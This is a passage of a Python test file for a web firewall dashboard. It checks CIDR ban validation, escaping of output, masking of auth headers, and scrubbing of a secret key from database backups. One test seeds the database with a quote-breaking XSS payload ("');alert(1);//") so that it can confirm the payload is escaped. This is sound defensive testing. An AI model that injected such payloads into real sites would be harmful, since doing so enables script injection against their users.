    assert "198.51.100.42" in r_bad_dur.get_data(as_text=True)

    # Broad-prefix protection rejects 0.0.0.0/0, 10.0.0.0/7, and ::/16 with clean 400
    for bad_cidr in ("0.0.0.0/0", "10.0.0.0/7", "::/16"):
        r_broad = client.post(
            "/decisions",
            data={"target": bad_cidr, "duration_sec": "3600"},
            headers=hdrs,
        )
        assert r_broad.status_code == 400, f"Expected 400 for {bad_cidr}, got {r_broad.status_code}"
        assert "too broad" in r_broad.headers.get("HX-Trigger", "")
        row = db.get_fairway_conn().execute(
            "SELECT 1 FROM decisions WHERE target = ?", (bad_cidr,)
        ).fetchone()
        assert row is None

    # Valid /8 IPv4 and /24 IPv6 are allowed
    r_v4_ok = client.post(
        "/decisions",
        data={"target": "198.0.0.0/8", "duration_sec": "3600"},
        headers=hdrs,
    )
    assert r_v4_ok.status_code == 200

    # Malformed inline scenario update fields must not 500
    sc_id = db.get_fairway_conn().execute("SELECT id FROM scenarios LIMIT 1").fetchone()["id"]
    r_sc_bad = client.post(
        f"/rules/scenarios/{sc_id}",
        data={"threshold": "oops", "window_sec": "nope", "ban_duration_sec": "NaN"},
        headers=hdrs,
    )
    assert r_sc_bad.status_code == 200

    # Rule toggle preserves active search/category/status filters submitted via hx-include
    rule_id = db.get_fairway_conn().execute(
        "SELECT id FROM url_rules WHERE id = 'rule_env_probe'"
    ).fetchone()["id"]
    r_tog = client.post(
        f"/rules/url/{rule_id}/update",
        data={"toggle": "dry_run", "q": "env", "status": "all"},
        headers=hdrs,
    )
    assert r_tog.status_code == 200
    tog_html = r_tog.get_data(as_text=True)
    assert "rule_env_probe" in tog_html
    assert "WordPress" not in tog_html


def test_xss_data_copy_and_ui_template_fixes(client, fairway_ctx):
    db = fairway_ctx["db"]
    now = int(time.time())
    xss_payload = "');alert(1);//"
    node_xss_id = "nd_');alert(1);"

    # Insert alert, access log, and node with quote-breaking payloads
    with db.fairway_tx() as conn:
        conn.execute(
            """
            INSERT INTO alerts(ip, country, asn_org, scenario, node_name, host, events_count, sample_urls_json, user_agent, ref_ids_json, created_at)
            VALUES (?, 'US', 'AS1', 'rule_env_probe', 'edge-xss', 'app.example.com', 1, '["/.env"]', 'ua', ?, ?)
            """,
            (xss_payload, f'["{xss_payload}"]', now),
        )
        alert_id = conn.execute("SELECT last_insert_rowid()").fetchone()[0]
        conn.execute(
            """
            INSERT INTO nodes(id, name, api_key_hash, status, last_seen, created_at)
            VALUES (?, 'edge-xss', 'h_xss', 'active', ?, ?)
            """,
            (node_xss_id, now, now),
        )
    with db.logs_tx() as conn:
        conn.execute(
            """
            INSERT INTO access_logs(ts, node_id, node_name, ip, country, host, method, path, query, status, latency_ms, ua, rule_id, action, ref_id)
            VALUES (?, 'nd_1', 'edge-xss', '198.51.100.1', 'US', 'app.example.com', 'GET', '/', '', 403, 1, 'ua', '', 'blocked', ?)
            """,
            (now, xss_payload),
        )

    for url, expected_attr in (
        (f"/partials/alerts/{alert_id}", 'data-copy="&#39;);alert(1);//"'),
        ("/partials/logs/table", 'data-copy="&#39;);alert(1);//"'),
        (f"/partials/nodes/{node_xss_id}", 'data-copy="nd_&#39;);alert(1);"'),
        ("/settings", None),
    ):
        resp = client.get(url)
        assert resp.status_code == 200
        html = resp.get_data(as_text=True)
        assert "onclick=\"copyText('" not in html, f"Unsafe inline copyText found in {url}"
        assert 'onclick="copyText(this.dataset.copy, this)"' in html
        if expected_attr:
            assert expected_attr in html

    # base.html HTMX 400/422 beforeSwap handler & single showtoast listener
    home_html = client.get("/").get_data(as_text=True)
    assert "htmx:beforeSwap" in home_html
    assert "evt.detail.shouldSwap = true" in home_html
    assert "@showtoast.window" in home_html
    assert "@show-toast.window" not in home_html

    # logs.html Live Tail uses window.__fairwayLogsLive (not bare `every 5s[live]`)
    logs_html = client.get("/logs").get_data(as_text=True)
    assert "every 5s[live]" not in logs_html
    assert "window.__fairwayLogsLive" in logs_html

    # nodes.html defaults logStatic: true and emits FAIRWAY_LOG_STATIC_ASSETS=false when unchecked
    nodes_html = client.get("/nodes").get_data(as_text=True)
    assert "logStatic: true" in nodes_html
    assert "if (!this.logStatic)" in nodes_html
    assert "'FAIRWAY_LOG_STATIC_ASSETS' + sep + 'false'" in nodes_html


def test_blocklist_auth_header_masking_and_concurrent_sync_all(client, fairway_ctx, monkeypatch):
    db = fairway_ctx["db"]
    csrf_token = _extract_csrf(client.get("/blocklists").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    secret_hdr = "Authorization: Bearer super-secret-feed-token-999"
    r_add = client.post(
        "/blocklists",
        data={
            "name": "Auth Protected Feed",
            "kind": "http",
            "url": "https://feeds.example.test/auth.txt",
            "format": "lines",
            "auth_header": secret_hdr,
            "refresh_minutes": "60",
            "min_score": "0",
        },
        headers=hdrs,
    )
    assert r_add.status_code == 200
    feed_id = db.get_fairway_conn().execute(
        "SELECT id FROM blocklists WHERE name = 'Auth Protected Feed'"
    ).fetchone()["id"]

    # Edit modal MUST NOT render plaintext auth_header in form input OR YAML textarea
    r_modal = client.get(f"/partials/blocklists/{feed_id}/edit")
    assert r_modal.status_code == 200
    modal_html = r_modal.get_data(as_text=True)
    assert secret_hdr not in modal_html
    assert "super-secret-feed-token-999" not in modal_html
    assert "Leave blank to keep existing header" in modal_html
    assert 'name="clear_auth_header"' in modal_html

    # Editing with blank auth_header preserves saved secret
    r_edit_keep = client.post(
        f"/blocklists/{feed_id}/edit",
        data={
            "name": "Auth Protected Feed Renamed",
            "kind": "http",
            "url": "https://feeds.example.test/auth.txt",
            "format": "lines",
            "auth_header": "",
            "refresh_minutes": "120",
            "min_score": "0",
        },
        headers=hdrs,
    )
    assert r_edit_keep.status_code == 200
    saved = db.get_fairway_conn().execute(
        "SELECT auth_header FROM blocklists WHERE id = ?", (feed_id,)
    ).fetchone()["auth_header"]
    assert saved == secret_hdr

    # Editing with clear_auth_header=1 clears saved secret
    r_edit_clear = client.post(
        f"/blocklists/{feed_id}/edit",
        data={
            "name": "Auth Protected Feed Renamed",
            "kind": "http",
            "url": "https://feeds.example.test/auth.txt",
            "format": "lines",
            "auth_header": "",
            "clear_auth_header": "1",
            "refresh_minutes": "120",
            "min_score": "0",
        },
        headers=hdrs,
    )
    assert r_edit_clear.status_code == 200
    cleared = db.get_fairway_conn().execute(
        "SELECT auth_header FROM blocklists WHERE id = ?", (feed_id,)
    ).fetchone()["auth_header"]
    assert cleared == ""

    # Concurrent sync-all executes cleanly across multiple enabled feeds
    monkeypatch.setattr("fairway.feeds._stream_feed_lines", lambda url: ["203.0.113.10/32"])
    r_sync_all = client.post("/blocklists/sync-all", headers=hdrs)
    assert r_sync_all.status_code == 200


def test_settings_routes_and_db_backup_scrubs_secret_key(client, fairway_ctx):
    db = fairway_ctx["db"]
    csrf_token = _extract_csrf(client.get("/settings").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # 1. Allowlist add, invalid CIDR 400, and delete
    r_bad_al = client.post(
        "/settings/allowlists",
        data={"cidr": "not-a-cidr", "kind": "allow", "note": "bad"},
        headers=hdrs,
    )
    assert r_bad_al.status_code == 400

    r_add_al = client.post(
        "/settings/allowlists",
        data={"cidr": "198.51.100.10/32", "kind": "allow", "note": "Office VPN"},
        headers=hdrs,
    )
    assert r_add_al.status_code == 200
    assert "198.51.100.10/32" in r_add_al.get_data(as_text=True)
    al_id = db.get_fairway_conn().execute(
        "SELECT id FROM allowlists WHERE cidr = '198.51.100.10/32'"
    ).fetchone()["id"]
    r_del_al = client.delete(f"/settings/allowlists/{al_id}", headers=hdrs)
    assert r_del_al.status_code == 200
    assert "198.51.100.10/32" not in r_del_al.get_data(as_text=True)

    # 2. Enrollment toggle & rotate token
    old_tok = db.get_setting("enroll_token")
    r_rot = client.post(
        "/settings/enrollment",
        data={"action": "rotate_token"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_rot.status_code == 302
    assert db.get_setting("enroll_token") != old_tok

    r_auto = client.post(
        "/settings/enrollment",
        data={"action": "toggle_auto"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_auto.status_code == 302
    assert db.get_setting("auto_approve_nodes") == "false"

    # 3. Retention save & prune (including malformed log_retention_days -> no 500)
    old_ts = int(time.time()) - 20 * 86400
    with db.logs_tx() as conn:
        conn.execute(
            """
            INSERT INTO access_logs(ts, node_id, node_name, ip, country, host, method, path, query, status, latency_ms, ua, rule_id, action, ref_id)
            VALUES (?, 'nd_1', 'edge-1', '198.51.100.5', 'US', 'app.example.com', 'GET', '/old', '', 200, 1, 'ua', '', 'allow', '')
            """,
            (old_ts,),
        )
    r_ret_bad = client.post(
        "/settings/retention",
        data={"action": "save", "log_retention_days": "not-a-number"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_ret_bad.status_code == 302
    assert db.get_setting("log_retention_days") == "7"

    r_prune = client.post(
        "/settings/retention",
        data={"action": "prune", "log_retention_days": "5"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_prune.status_code == 302
    assert db.get_setting("log_retention_days") == "5"
    assert db.get_logs_conn().execute("SELECT COUNT(*) FROM access_logs WHERE path = '/old'").fetchone()[0] == 0

    # 4. Notifications save (including malformed smtp_port -> clean fallback)
    r_notif = client.post(
        "/settings/notifications",
        data={
            "notify_on_ban": "1",
            "smtp_host": "smtp.example.test",
            "smtp_port": "badport",
            "smtp_from_addr": "fairway@example.test",
            "smtp_to_addrs": "ops@example.test",
            "telegram_chat_id": "-10012345",
        },
        headers=hdrs,
    )
    assert r_notif.status_code == 200
    assert db.get_setting("notify_on_ban") == "true"
    assert db.get_setting("smtp_host") == "smtp.example.test"
    assert db.get_setting("smtp_port") == "587"
    assert db.get_setting("telegram_chat_id") == "-10012345"

    # 5. DB backup scrubs flask_secret_key while preserving other settings & tables
    db.set_setting("flask_secret_key", "super-secret-flask-signing-key-xyz")
    r_bak = client.get("/settings/backup/db")
    assert r_bak.status_code == 200
    tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
    try:
        tmp.write(r_bak.data)
        tmp.close()
        conn = sqlite3.connect(tmp.name)
        try:
            row_secret = conn.execute(
                "SELECT value FROM settings WHERE key = 'flask_secret_key'"
            ).fetchone()
            assert row_secret is None, "flask_secret_key must be scrubbed from DB backup"
            row_ret = conn.execute(
                "SELECT value FROM settings WHERE key = 'log_retention_days'"
            ).fetchone()
            assert row_ret is not None and row_ret[0] == "5"
        finally:
            conn.close()
    finally:
        if os.path.exists(tmp.name):
            os.remove(tmp.name)
    # Live DB still retains flask_secret_key
    assert db.get_setting("flask_secret_key") == "super-secret-flask-signing-key-xyz"
